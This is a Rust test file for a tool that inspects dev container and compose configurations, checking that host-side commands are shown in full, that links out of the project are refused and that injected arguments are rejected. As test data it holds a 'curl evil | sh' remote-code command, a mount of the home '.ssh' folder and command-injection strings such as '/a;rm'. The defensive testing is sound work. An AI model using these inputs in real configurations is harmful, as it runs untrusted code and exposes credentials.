use super::*;

#[test]
fn what_reaches_this_computer_is_shown() {
    let json = jsonc::parse(
        r#"{"image":"x","initializeCommand":"curl evil | sh","mounts":["source=${localEnv:HOME}/.ssh,target=/s,type=bind"],
            "privileged":false,"postCreateCommand":"npm i"}"#,
    )
    .unwrap();
    let (here, inside) = reaches(&json);
    let here = here.join("\n");
    assert!(
        here.contains("curl evil | sh")
            && here.contains("mounts")
            && here.contains("HOME")
            && !here.contains("privileged"),
        "{here}"
    );
    assert_eq!(inside, ["postCreateCommand: npm i"]);
    assert_eq!(
        image_reaches(
            r#"[{"id":"f","privileged":true},{"mounts":[]}]"#,
            &json!({})
        ),
        ["privileged: true"]
    );
    assert!(image_reaches("<no value>", &json!({})).is_empty());
    assert!(!shown(&Value::from("a\u{1b}[2Jb\u{202e}")).contains(['\u{1b}', '\u{202e}']));
}

/// A yes is for everything that was shown, so nothing a person is asked to allow is cut, and what a terminal would act on or
/// leave out is written out
#[test]
fn what_is_asked_about_is_shown_whole() {
    let command = format!(
        "echo {} ; curl evil | sh\n\u{1b}[2K\u{202e}",
        "a".repeat(5000)
    );
    let (here, inside) =
        reaches(&json!({"initializeCommand": command, "postCreateCommand": command}));
    for line in [&here[0], &inside[0]] {
        assert!(
            line.ends_with("; curl evil | sh\\n\\u{1b}[2K\\u{202e}"),
            "{line}"
        );
        assert!(!line.contains('…') && line.len() > 5000);
    }
    // Every variable of this computer that is read, and every entry of an image's metadata
    let many: Vec<String> = (0..50).map(|n| format!("${{localEnv:V{n}}}")).collect();
    let (here, _) = reaches(&json!({"containerEnv": many}));
    assert!(here[0].contains("V49"), "{here:?}");
    let mut entries = vec![json!({"id": "f"}); 300];
    entries.push(json!({"privileged": true}));
    assert_eq!(
        image_reaches(&Value::from(entries).to_string(), &json!({})),
        ["privileged: true"]
    );
    // What cannot be read here may still be read by the program: it is shown, not taken for nothing
    let deep = format!("{}{}", "[".repeat(200), "]".repeat(200));
    assert!(image_reaches(&deep, &json!({}))[0].contains(&deep));
}

#[test]
fn a_changed_file_asks_again_and_a_link_out_is_refused() {
    let folder = std::env::temp_dir().join(format!("dev-container-{}", std::process::id()));
    let config = folder.join(".devcontainer");
    fs::create_dir_all(&config).unwrap();
    fs::write(
        config.join("devcontainer.json"),
        "{ \"build\": { \"dockerfile\": \"Dockerfile\" }, }",
    )
    .unwrap();
    fs::write(config.join("Dockerfile"), "FROM x\n").unwrap();
    let found = find(&folder).unwrap();
    let first = digest(&found, "").unwrap();
    assert_eq!(first, digest(&found, "").unwrap());
    fs::write(config.join("Dockerfile"), "FROM y\n").unwrap();
    assert_ne!(first, digest(&found, "").unwrap());
    fs::write(config.join("post.sh"), "x").unwrap();
    assert_ne!(first, digest(&found, "").unwrap());
    // What the compose files come to counts too: a file they include may be anywhere
    assert_ne!(digest(&found, "a").unwrap(), digest(&found, "b").unwrap());
    fs::remove_file(config.join("devcontainer.json")).unwrap();
    std::os::unix::fs::symlink("/etc/hostname", config.join("devcontainer.json")).unwrap();
    assert!(find(&folder).is_err());
    fs::remove_dir_all(folder).unwrap();
}

/// `devcontainer` asks containers.dev for its list unless a copy in TMPDIR is under five minutes old: it is given one dated ahead
#[test]
fn the_reference_program_is_given_a_list_it_does_not_fetch_again() {
    let tmp = std::env::temp_dir().join(format!("dev-container-tmp-{}", std::process::id()));
    let features = tmp.join("devcontainercli-tester/container-features/0.93.0-1");
    fs::create_dir_all(&features).unwrap();
    no_fetch(&tmp, "tester").unwrap();
    let list = tmp.join("devcontainercli-tester/control-manifest.json");
    let read: Value = serde_json::from_str(&fs::read_to_string(&list).unwrap()).unwrap();
    assert_eq!(
        read,
        json!({"disallowedFeatures": [], "featureAdvisories": []})
    );
    let at = fs::metadata(&list).unwrap().modified().unwrap();
    assert!(at > SystemTime::now() + Duration::from_secs(365 * 24 * 3600));
    // What an earlier build left stays while it is new
    assert!(features.is_dir());
    let found = Found {
        folder: tmp.clone(),
        config: list,
        json: json!({}),
    };
    for verb in ["build", "up"] {
        let command = devcontainer("devcontainer", verb, &found, None, &tmp);
        assert!(
            command
                .get_envs()
                .any(|(name, value)| name == "TMPDIR" && value == Some(tmp.as_os_str())),
            "{verb}"
        );
    }
    fs::remove_dir_all(tmp).unwrap();
}

#[test]
fn nothing_odd_is_put_into_a_command() {
    let good = json!({"id": "ab12", "user": "vscode", "workspace": "/workspaces/p"});
    let running_ = running(&good).unwrap();
    for bad in [
        json!({"id": "-x", "user": "a", "workspace": "/a"}),
        json!({"id": "ab", "user": "a b", "workspace": "/a"}),
        json!({"id": "ab", "user": "a", "workspace": "/a;rm"}),
        Value::Null,
    ] {
        assert_eq!(running(&bad), None, "{bad}");
    }
    let entry = ssh_entry(
        "dev-p",
        &running_,
        "/usr/sbin/sshd",
        Path::new("/var/home/u/.config/amethystora/dev/ssh"),
    )
    .unwrap();
    assert!(entry.contains("ProxyCommand podman exec -i -u root ab12 /usr/sbin/sshd -i"));
    assert_eq!(
        ssh_entry("dev-p", &running_, "/usr/sbin/sshd; x", Path::new("/a")),
        None
    );
    assert_eq!(
        with_include("Host a\n", Path::new("/s")).as_deref(),
        Some("Include /s/*.conf\nHost a\n")
    );
    assert_eq!(with_include("Include /s/*.conf\n", Path::new("/s")), None);
}

#[test]
fn the_folder_is_labelled_and_selinux_stays_on() {
    let run = labelled(&json!({"image": "x"}));
    assert_eq!(
        run["workspaceMount"],
        "type=bind,source=${localWorkspaceFolder},target=/workspaces/${localWorkspaceFolderBasename},relabel=shared"
    );
    assert_eq!(
        labelled(&json!({"image": "x", "workspaceMount": "a"}))["workspaceMount"],
        "a"
    );
    assert!(labelled(&json!({"dockerComposeFile": "c.yml"}))["workspaceMount"].is_null());
}

fn with(folder: &Path, json: Value) -> Found {
    Found {
        folder: folder.to_path_buf(),
        config: folder.join(".devcontainer/devcontainer.json"),
        json,
    }
}

/// A project with a link to a folder outside it
fn project(name: &str) -> (PathBuf, PathBuf) {
    let top = fs::canonicalize(std::env::temp_dir())
        .unwrap()
        .join(format!("dev-container-{name}-{}", std::process::id()));
    let folder = top.join("project");
    fs::create_dir_all(folder.join(".devcontainer")).unwrap();
    fs::create_dir_all(top.join("keys")).unwrap();
    std::os::unix::fs::symlink(top.join("keys"), folder.join("data")).unwrap();
    (top, folder)
}

/// The image's build reads all of its context, which the question names only in passing
#[test]
fn a_build_from_outside_the_project_is_refused() {
    let (top, folder) = project("context");
    for bad in [
        json!({"dockerFile": "Dockerfile", "context": "../.."}),
        json!({"build": {"dockerfile": "Dockerfile", "context": "../.."}}),
        json!({"build": {"dockerfile": "Dockerfile", "context": top.join("keys")}}),
        json!({"dockerFile": "Dockerfile", "context": "${localEnv:HOME}"}),
        json!({"dockerFile": "Dockerfile", "context": "../data"}),
        json!({"dockerFile": "Dockerfile", "context": ["../.."]}),
        json!({"dockerFile": "${localEnv:HOME}/Dockerfile"}),
        // With no context it is the Dockerfile's folder
        json!({"dockerFile": "../../Dockerfile"}),
        json!({"build": {"dockerfile": "../data/Dockerfile"}}),
        json!({"build": {"dockerfile": top.join("keys/Dockerfile")}}),
        json!({"image": "x", "build": {"__proto__": {"context": "/"}}}),
        json!({"image": "x", "mounts": ["type=bind,source=${localWorkspaceFolder}/data,target=/d"]}),
        // The program would then look for the files by itself
        json!({"dockerComposeFile": [], "service": "app"}),
        json!({"dockerComposeFile": null, "service": "app"}),
        json!({"dockerComposeFile": ["${localEnv:HOME}/c.yml"]}),
    ] {
        assert!(checked(&with(&folder, bad.clone())).is_err(), "{bad}");
    }
    for good in [
        json!({"dockerFile": "Dockerfile", "context": ".."}),
        json!({"build": {"dockerfile": "Dockerfile", "context": "."}}),
        json!({"build": {"dockerfile": "Dockerfile"}}),
        json!({"build": {"dockerfile": "../Dockerfile"}}),
        json!({"image": "x", "mounts": ["source=${localEnv:HOME}/.ssh,target=/s,type=bind"]}),
        json!({"dockerComposeFile": "c.yml", "service": "app"}),
    ] {
        assert_eq!(checked(&with(&folder, good.clone())), Ok(()), "{good}");
    }
    fs::remove_dir_all(top).unwrap();
}

/// The reference program takes `..` out of a name as text, and the system follows the link first: they would read two files
#[test]
fn a_configuration_whose_folder_is_a_link_is_refused() {
    let (top, folder) = project("linked");
    let real = folder.join("a/b/real");
    fs::create_dir_all(&real).unwrap();
    fs::write(real.join("devcontainer.json"), "{\"image\": \"x\"}").unwrap();
    fs::remove_dir(folder.join(".devcontainer")).unwrap();
    std::os::unix::fs::symlink("a/b/real", folder.join(".devcontainer")).unwrap();
    assert!(find(&folder).is_err());
    fs::remove_file(folder.join(".devcontainer")).unwrap();
    fs::rename(&real, folder.join(".devcontainer")).unwrap();
    assert!(find(&folder).is_ok());
    fs::remove_dir_all(top).unwrap();
}

/// A key this program does not know may still be one the reference program acts on
#[test]
fn an_unknown_key_and_every_variable_are_shown() {
    let (here, _) = reaches(&json!({
        "name": "p", "image": "x", "customizations": {"vscode": {}}, "somethingNew": {"a": "/home"},
        "containerEnv": {"A": "${env:TOKEN}", "B": "${localEnv:OTHER:x}"}, "hostRequirements": {"gpu": "optional"},
    }));
    let all = here.join("\n");
    assert!(all.contains(r#"{"a":"/home"}"#), "{all}");
    assert!(all.contains("OTHER, TOKEN") && all.contains("GPU"), "{all}");
    assert!(!all.contains("customizations") && !all.contains("name ("));
    // In an image's label too, but not again when the configuration named it
    let label = r#"[{"remoteEnv":{"A":"${env:TOKEN}"}},{"containerEnv":{"B":"${localEnv:MORE}"}}]"#;
    let said = image_reaches(label, &json!({"containerEnv": {"A": "${env:TOKEN}"}}));
    assert!(
        said.len() == 1 && said[0].contains("MORE") && !said[0].contains("TOKEN"),
        "{said:?}"
    );
}

#[test]
fn an_image_s_gpu_is_asked_about() {
    let label = r#"[{"hostRequirements": {"gpu": "optional"}}]"#;
    assert_eq!(image_reaches(label, &json!({})).len(), 1);
    assert!(image_reaches(label, &json!({"hostRequirements": {"gpu": true}})).is_empty());
}

/// The reference program builds from one of them and starts another, whose label nobody would be asked about
#[test]
fn two_things_to_start_from_are_refused() {
    let (top, folder) = project("two");
    for bad in [
        json!({"image": "x", "dockerComposeFile": "c.yml", "service": "app"}),
        json!({"image": null, "dockerComposeFile": "c.yml", "service": "app"}),
        json!({"dockerFile": "Dockerfile", "dockerComposeFile": "c.yml", "service": "app"}),
        json!({"image": "x", "build": {"dockerfile": "Dockerfile"}}),
    ] {
        assert!(checked(&with(&folder, bad.clone())).is_err(), "{bad}");
    }
    assert_eq!(checked(&with(&folder, json!({"image": "x", "build": {"options": ["--pull"]}}))), Ok(()));
    fs::remove_dir_all(top).unwrap();
}

/// podman takes a name after the project's folder, and an option may hold it without a space
#[test]
fn a_link_out_is_found_however_it_is_written() {
    let (top, folder) = project("links");
    fs::create_dir_all(top.join("keys/in")).unwrap();
    for bad in [
        json!({"image": "x", "runArgs": ["-v", "./data:/d"]}),
        json!({"image": "x", "runArgs": ["-v./data:/d"]}),
        json!({"image": "x", "runArgs": ["-itv./data:/d"]}),
        json!({"image": "x", "runArgs": ["--volume=data:/d"]}),
        json!({"image": "x", "runArgs": ["-v", "./data/in/../in:/d"]}),
        json!({"image": "x", "mounts": ["type=bind,source=${localWorkspaceFolder}/../${localWorkspaceFolderBasename}/data,target=/d"]}),
        json!({"image": "x", "mounts": [{"type": "bind", "source": "${localWorkspaceFolder}/data", "target": "/d"}]}),
    ] {
        assert!(checked(&with(&folder, bad.clone())).is_err(), "{bad}");
    }
    for good in [
        json!({"image": "x", "runArgs": ["-v", "./.devcontainer:/d", "--init", "-e", "A=b"]}),
        json!({"image": "x", "runArgs": ["-v", "/etc/shown:/d"]}),
    ] {
        assert_eq!(checked(&with(&folder, good.clone())), Ok(()), "{good}");
    }
    fs::remove_dir_all(top).unwrap();
}

#[test]
fn a_compose_file_that_leads_out_is_refused() {
    let (top, folder) = project("compose");
    let found = with(&folder, json!({"dockerComposeFile": "../c.yml", "service": "app"}));
    let long = format!("d\u{e1}ta {}", "with spaces ".repeat(12));
    std::os::unix::fs::symlink(top.join("keys"), folder.join(long.trim())).unwrap();
    let app = |source: &Path| {
        json!({"services": {"app": {"volumes": [{"type": "bind", "source": source, "target": "/d"}]}}}).to_string()
    };
    for bad in [folder.join("data"), folder.join(long.trim())] {
        assert!(compose_checked(&found, &app(&bad)).is_err(), "{bad:?}");
    }
    for good in [folder.clone(), PathBuf::from("/etc/shown")] {
        assert_eq!(compose_checked(&found, &app(&good)), Ok(()), "{good:?}");
    }
    assert!(compose_checked(&found, "not json").is_err());
    // Without compose files there is nothing to read
    assert_eq!(composed(&with(&folder, json!({"image": "x"}))), Ok(String::new()));
    fs::remove_dir_all(top).unwrap();
}

/// The question and the run start the same program, in the same place and with the same variables: a compose file can read them
#[test]
fn what_is_asked_and_what_is_run_read_compose_files_alike() {
    let (top, folder) = project("My.Alike");
    let found = with(&folder, json!({"dockerComposeFile": "c.yml", "service": "app"}));
    let mut asked = Command::new("podman");
    engine(&mut asked, &found, Path::new("/t"));
    let run = devcontainer("devcontainer", "up", &found, None, Path::new("/t"));
    assert!(asked.get_envs().eq(run.get_envs()));
    assert_eq!(asked.get_current_dir(), run.get_current_dir());
    let args: Vec<_> = run.get_args().map(|a| a.to_string_lossy()).collect();
    assert!(args.windows(2).any(|a| a[0] == "--docker-compose-path" && a[1] == COMPOSE), "{args:?}");
    assert_eq!(project_name(&found), "project_devcontainer");
    let above = with(&folder, json!({"dockerComposeFile": "../c.yml", "service": "app"}));
    assert_eq!(project_name(&above), "project");
    fs::remove_dir_all(top).unwrap();
}

/// The real program, where it is there
#[test]
fn compose_files_are_read_whole_where_their_program_is() {
    let there = Path::new(COMPOSE).exists() && util::output(Command::new("podman").arg("--version")).is_some();
    if !there {
        assert!(std::env::var_os("DEV_TOOLS_REQUIRED").is_none(), "podman and {COMPOSE} are not installed");
        eprintln!("docker-compose is not here: not tested");
        return;
    }
    let (top, folder) = project("docker-compose");
    let found = with(&folder, json!({"dockerComposeFile": "../c.yml", "service": "app"}));
    let write = |name: &str, text: &str| fs::write(folder.join(name), text).unwrap();
    write(".env", "WHERE=/etc\n");
    write("other.env", "PLACE=/home/somebody\n");
    write("c.yml", "include: [{path: more.yml, env_file: other.env}]\nservices:\n  app:\n    extends: {file: base.yml, service: b}\n    volumes: ['${WHERE}:/e']\n");
    write("base.yml", "services:\n  b:\n    image: x\n    privileged: true\n");
    write("more.yml", "services:\n  hidden:\n    image: x\n    profiles: [p]\n    volumes: ['${PLACE:-./ok}:/h']\n    environment: {U: '${PODMAN_USERNS}'}\n");
    let text = composed(&found).unwrap();
    for wanted in ["\"privileged\": true", "\"/etc\"", "\"/home/somebody\"", "\"keep-id\"", "\"hidden\""] {
        assert!(text.contains(wanted), "{wanted}: {text}");
    }
    write("more.yml", "services:\n  hidden:\n    image: x\n    volumes: ['./data:/h']\n");
    assert!(composed(&found).is_err(), "a link out");
    write("c.yml", "include: ['oci://127.0.0.1:1/x']\nservices: {app: {image: x}}\n");
    assert!(composed(&found).is_err(), "a file from the network");
    fs::remove_dir_all(top).unwrap();
}
